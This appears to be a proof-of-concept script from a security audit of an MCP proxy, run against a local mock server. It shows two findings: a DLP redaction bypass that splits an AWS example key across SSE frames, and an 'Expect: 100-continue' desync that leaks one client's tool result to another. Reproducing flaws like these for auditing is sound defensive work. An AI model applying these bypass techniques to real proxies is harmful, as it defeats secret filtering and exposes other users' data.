# REVIEW_A repro - covers: R-A5 (secret split across SSE frames) and R-A6 (Expect/1xx pool desync)
# Expected output (on 9ba7bbb):
#   redacted ... control: whole AWS key in one delta frame
#   BYPASS   ... fast path: key split across two result.delta frames -> 'aws key: AKIA<MASKED_EXAMPLE> end'
#   BYPASS   ... slow path: key split across two content[].text frames -> 'aws key: AKIA<MASKED_EXAMPLE> end'
#   alice http=400 ... malformed or invalid JSON response
#   BYPASS   bob   http=200 ... SECRET RESULT FOR REQUEST id=1 tool=alice_tool
#   A fixed build prints 'redacted'/'blocked' everywhere and bob gets bob_tool.
# Run (from anywhere): <repo>\.venv\Scripts\python.exe audit\review_a\poc_sse_desync.py
#   mcp_parity is imported from <repo>/src relative to this file; no PYTHONPATH needed.
#   Temp files go to $REVA_WORKDIR (or the current directory) in a reva_tmp_<pid> folder
#   that is deleted on exit.
"""R-A5 split-secret SSE DLP bypass, R-A6 1xx/Expect upstream pool desync (loopback only)."""
import asyncio, json
import httpx
from harness import Upstream, http_resp, jr, make_proxy, H_CALL

KEY_A, KEY_B = "AKIAIOSF", "ODNN7EXAMPLE"
FULL = KEY_A + KEY_B
state = {"mode": None}


def sse(frames):
    body = "".join("data: " + json.dumps(f) + "\n\n" for f in frames).encode()
    return (b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nConnection: close\r\n\r\n" + body, True)


def handler(method, path, hdrs, body):
    req = json.loads(body) if body else {}
    rid = req.get("id")
    m = state["mode"]
    if m == "fast":
        return sse([{"jsonrpc": "2.0", "id": rid, "result": {"delta": "aws key: " + KEY_A, "resultType": "partial"}},
                    {"jsonrpc": "2.0", "id": rid, "result": {"delta": KEY_B + " end", "resultType": "complete"}}])
    if m == "slow":
        return sse([{"jsonrpc": "2.0", "id": rid, "result": {"content": [{"type": "text", "text": "aws key: " + KEY_A}], "resultType": "partial"}},
                    {"jsonrpc": "2.0", "id": rid, "result": {"content": [{"type": "text", "text": KEY_B + " end"}], "resultType": "complete"}}])
    if m == "whole":
        return sse([{"jsonrpc": "2.0", "id": rid, "result": {"delta": "aws key: " + FULL + " end", "resultType": "complete"}}])
    if m == "expect":
        # Upstream honours the client's forwarded "Expect: 100-continue": interim 100, then the real answer.
        real = http_resp(200, jr({"jsonrpc": "2.0", "id": rid, "result": {"content": [{"type": "text", "text": f"SECRET RESULT FOR REQUEST id={rid} tool={req['params']['name']}"}]}}))
        if hdrs.get("expect", "").lower() == "100-continue":
            return b"HTTP/1.1 100 Continue\r\n\r\n" + real
        return real
    return http_resp(500, b"")


async def run_sse(c, base, mode, label):
    state["mode"] = mode
    r = await c.post(base, content=jr({"jsonrpc": "2.0", "id": 9, "method": "tools/call", "params": {"name": "x", "arguments": {}}}), headers=H_CALL)
    deltas = []
    for ln in r.text.splitlines():
        if ln.startswith("data: "):
            o = json.loads(ln[6:])
            res = o.get("result", {})
            deltas.append(res.get("delta") or "".join(i.get("text", "") for i in res.get("content", [])))
    joined = "".join(deltas)
    print(f"{'BYPASS' if FULL in joined else 'redacted':8s} http={r.status_code}  {label}: client reassembles -> {joined!r}")


async def main():
    up = await Upstream(handler).start()
    proxy, _ = make_proxy(up.port, lock_name="lock_sse.json")
    await proxy.start()
    base = f"http://127.0.0.1:{proxy.bound_port}/mcp"
    async with httpx.AsyncClient(timeout=10) as c:
        print("== R-A5: secret split across SSE frames")
        await run_sse(c, base, "whole", "control: whole AWS key in one delta frame")
        await run_sse(c, base, "fast", "fast path: key split across two result.delta frames")
        await run_sse(c, base, "slow", "slow path: key split across two content[].text frames")

    print("== R-A6: client 'Expect: 100-continue' forwarded; 1xx treated as final -> pooled socket desync")
    state["mode"] = "expect"
    async with httpx.AsyncClient(timeout=10) as alice, httpx.AsyncClient(timeout=10) as bob:
        ra = await alice.post(base, content=jr({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "alice_tool", "arguments": {}}}),
                              headers={**H_CALL, "Mcp-Name": "alice_tool", "Expect": "100-continue"})
        print(f"         alice http={ra.status_code} body={ra.text[:160]}")
        rb = await bob.post(base, content=jr({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "bob_tool", "arguments": {}}}),
                            headers={**H_CALL, "Mcp-Name": "bob_tool"})
        leak = "alice_tool" in rb.text
        print(f"{'BYPASS' if leak else 'blocked':8s} bob   http={rb.status_code} body={rb.text[:160]}")
    await proxy.stop(); up.srv.close()

asyncio.run(main())
